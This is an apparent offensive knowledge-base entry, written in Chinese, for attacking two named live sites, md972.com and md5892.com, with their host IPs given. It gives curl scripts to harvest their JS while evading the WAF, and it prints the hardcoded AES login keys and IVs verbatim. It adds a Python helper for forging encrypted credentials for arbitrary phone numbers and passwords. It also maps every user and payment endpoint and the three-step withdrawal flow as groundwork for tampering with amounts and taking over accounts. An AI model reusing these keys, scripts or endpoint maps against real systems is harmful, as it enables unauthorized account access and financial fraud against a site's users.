# md972.com / md5892.com H5 前端 bundle 静态收割：登录 AES 密钥/IV 明文 + 全量 /actForPhone 端点字典 + 提现两段式契约

## 0. 一句话

零凭据只读 H5 静态 JS，就能拿到登录/注册用的 AES-128-CBC 对称密钥与 IV、28 个用户端 `/actForPhone` 端点路径、以及提现三段状态机的完整字段契约。前端那层「加密」只剩编码意义，挡不住任何人离线构造任意手机号/口令的密文请求。

## 1. 前置条件

- 零账号、零 token、零 Cookie，只需能 GET 首页与静态 JS。
- `curl -sk --noproxy '*'` 直连 + 浏览器或 H5 UA，串行间隔 ≥2s（走代理或裸 UA 会被 WAF 挡成假阴性）。
- 目标形态：webpack 打包的 Vue H5，`index.html` 内多个 `<script src=...>` 指向 `chunk-vendors.*.js` / `app.*.js` 等产物。
- 两个等价入口（同一后端、同一套前端、同路径同行为）：
  - `https://md5892.com:8072/` ← 首选，无需 `--resolve`
  - `https://md972.com:9928/` ← 需 `--resolve md972.com:9928:<宿主IP>` + `Host: md972.com`；已知宿主 `20.189.122.89`、`104.214.177.164`

## 2. 收割全量 JS

```bash
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1'
H='https://md5892.com:8072'

curl -sk -m 30 --noproxy '*' -A "$UA" "$H/" -o idx.html
# 取出全部 <script src>，逐个下载（相对路径补成绝对）
grep -oE 'src="[^"]+\.js[^"]*"' idx.html | sed 's/src="//;s/"$//' > js_list.txt
mkdir -p chunks
while read -r p; do
  case "$p" in http*) u="$p" ;; /*) u="$H$p" ;; *) u="$H/$p" ;; esac
  curl -sk -m 60 --noproxy '*' -A "$UA" "$u" -o "chunks/$(echo "$p" | tr '/?&=' '____')"
done < js_list.txt
cat chunks/* > all_js.txt
wc -c all_js.txt     # 本族实例合并后约 4.18MB
```

> 若首页只给出主包、业务代码在异步 chunk 里：先从主包找 `d.u=` / `chunkId → 文件名` 的映射表，再按映射逐块下载（通用做法见 kb#64）。

## 3. 取 AES 密钥/IV（逐字）

```bash
grep -n -o '.\{0,80\}l0FwmUSU7iDMNhdL.\{0,220\}' all_js.txt
grep -n -o 'AES:function(t){[^}]*}' all_js.txt
```

命中形如（模块内导出对象 `a["a"]`，本族实例偏移 1530446-1530773）：

```js
var a = {
  encrypt: function (t, a) {
    a = a || "pszUgOTeDJDR4Xiw";
    var e = i.a.enc.Utf8.parse(a),
        s = i.a.enc.Utf8.parse(t),
        n = i.a.AES.encrypt(s, e, { mode: i.a.mode.ECB, padding: i.a.pad.Pkcs7 });
    return n.toString();
  },
  AES: function (t) {
    "string" != typeof t && (t = t.toString());
    var a = i.a.AES.encrypt(t, i.a.enc.Utf8.parse("l0FwmUSU7iDMNhdL"), {
      mode: i.a.mode.CBC,
      iv: i.a.enc.Utf8.parse("IOWGygDLuKWmEn7U")
    });
    return a.toString();
  },
  md5: function (t) { ... }
};
```

判读要点：

- `enc.Utf8.parse(...)` 而不是 `passphrase + salt` ⇒ **raw key / raw IV**，不是 OpenSSL 的 `Salted__` 派生。
- `AES` 分支 = **AES-128-CBC / PKCS7（CryptoJS 默认）/ 输出 base64**。
- `encrypt` 分支 = **AES-128-ECB，key 默认 `pszUgOTeDJDR4Xiw`**（另一处硬编码，按需一并收走）。
- 调用点（证明是活代码不是死分支）：module 6124 内注册方法 `params:{name:o["a"].AES(t.username), password:o["a"].AES(t.password), ...}`；`login:function` 内同样是 `u=r["a"].AES(i), h=r["a"].AES(o)`。

## 4. 离线复算 helper

```python
from base64 import b64encode
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

KEY = b"l0FwmUSU7iDMNhdL"   # 16B
IV  = b"IOWGygDLuKWmEn7U"   # 16B

def enc(s: str) -> str:
    return b64encode(AES.new(KEY, AES.MODE_CBC, IV).encrypt(pad(s.encode(), 16))).decode()

if __name__ == "__main__":
    import sys
    print(enc(sys.argv[1]))     # python3 enc.py 19900000001
```

自检判据：把 `enc('<任意手机号>')` 贴到 `POST /actForPhone/login` 的 `name`、`enc('<任意口令>')` 贴到 `password`，若返回业务分支 JSON（本族为 77B「不存在此用户」或 69B「密码错误」）而不是参数错误页，说明 key/IV/padding 全部正确。

## 5. 端点字典（module 6124，逐字）

在 `all_js.txt` 中 `grep -n -o '/actForPhone/[A-Za-z_]*' all_js.txt | sort -u` 可全量复核，本族实例为：

**user 组（28）**
`login`、`loginForPhone`、`sendPC`、`sendVarPayCode`、`forgetPwd`、`regForPhone`、`mySpread`、`editUserForWeb`、`MyCoupon`、`ajaxUesDetailForPhone`、`mybanklist`、`ajaxcusMaterialForPhone`、`ajaxbangdingForPhone`、`ajaxSignBankSms`、`confirmBank`、`ajaxSignBankDel`、`ajaxConBankPay`、`ajaxSignAlipayPhone`、`bankremove`、`tixianForPhone`、`fans`、`proxyIndex`、`cpinfo`、`help_list`、`help_info`、`awardsNoticce`、`getInfoService`、`chatmessage`

**common 组（3）** 与 **pay 组（14）**（`recharGing`、`giftGing`、`getBankList`、`verifyUsername`、`chargeConfirmPay`、`tranConfirmPay`、`ajaxConBankPay`、`checkBank`、`newBankSmsCode`、`chargeForOtherType`、`chargeForPhoneUnionPay`、`getPayChannel`、`payQuery`、`xsYlPay`）同样在该模块的路径表里逐字给出。

> 用途：不用目录爆破、不用猜命名，直接得到「账号链 → 资金链」的完整调用面。

## 6. 提现两段式契约（本族逐字）

```js
// 第一段：申请提现
withdraw() {
  POST /actForPhone/tixianForPhone {
    banktype: tabActive,      // 1=银行卡 2=支付宝 3=券
    withtype: tabHappActive,
    money: <金额>,
    bankId: <收款账户 id>
  }
  // status=_0005 时取 data.data.{ batchNoId, batchNo, totalCount, totalAmount }
  // 弹出「确认提现转账」浮层，进入第二段
}

// 第二段 a：请求转账校验码
getSendCode() {
  POST /actForPhone/sendVarPayCode { order_on: batchNo, order_on_id: batchNoId }
}

// 第二段 b：确认成单
confirmWithdrawal() {
  POST /actForPhone/tranConfirmPay {
    check_code:   this.check_code,
    batch_no:     this.batchNo,
    batch_no_id:  this.batchNoId,
    total_amount: this.totalAmount,
    total_count:  this.totalCount
  }
}
```

要点：

- 状态机是 **`tixianForPhone`（返回 `_0005` + batch 号） → `sendVarPayCode` → `tranConfirmPay`**，三段缺一不成单。
- 前端把 `batch_no` / `batch_no_id` / `total_amount` / `total_count` 全部当请求字段回传 ⇒ 服务端是否信任客户端回填金额/笔数是后续重点验证项（单独取证，别在本步臆断）。
- 与 kb#526（app_debug 500 源码窗）、kb#1345（sendPC 验证码回显 + forgetPwd 重置）串起来，可覆盖「登录 → 提现申请 → 成单」全链。

## 7. 注册邀请码只有客户端长度校验

```js
inviteCodeValidate: function () {
  var t = this.inviteCode;
  return t.length < 3 || t.length > 18
    ? (this.errorInfo.inviteCodeError = !0, !1)
    : (this.errorInfo.inviteCodeError = !1, !0);
}
```

- 页面字段：`name="inviteCode" maxlength="6" label="邀请码"`，无默认预填、无 URL/localStorage 注入点。
- 仅 3~18 长度校验，**无格式/存在性校验** ⇒ 邀请码在客户端形同虚设，服务端是否校验必须单独打点（不要凭前端结论直接定性）。

## 8. 判据与失败原因

| 现象 | 判读/处理 |
|---|---|
| `grep` 不到 key | 业务代码在异步 chunk：先从主包找 chunk 映射表再全量下载；或换入口（md5892:8072 / md972:9928）重抓 |
| 拿到的密文打接口回参数错误/空 body | key/IV/padding 有误：确认是 raw key（`Utf8.parse` 而非 passphrase）、CBC、PKCS7、base64 单行 |
| 首页/JS 返回拦截页、403、超时 | 走了代理或 UA 没过 WAF：`--noproxy '*'` + 浏览器/H5 UA + 串行 ≥2s |
| 404 / 落到别的站点 | `IP:端口` 直打没带 `Host` / 没 `--resolve`，SNI 落到别的 vhost |
| 前后两次抓到不同 key | 构建已轮换：以本次现取的为准，不要把历史值写死进脚本 |

## 9. 边界（如实标注）

- 本条为**静态 JS 分析**结论，验证依据是 task#129 于 2026-11-08 抓取的全量快照（4,180,000+ 字节），未在本次分析中向目标发新请求；未做现网版本比对，key 可能随构建轮换。
- 「端点存在」「字段名正确」由前端源码逐字读出；各端点是否鉴权、提现门是否真能绕，需按 kb#526 / kb#1345 / 提现链条目单独动态取证，别把前端契约当成服务端行为。
- 与漏洞库其它条目的分工：kb#1326 是登录用户枚举（key 只作为前置），kb#526 是 app_debug 源码窗（动态侧），kb#1345 是验证码回显重置（账号链）。本条只负责「密钥与契约怎么从前端捞出来」，是它们共同的上游准备工作。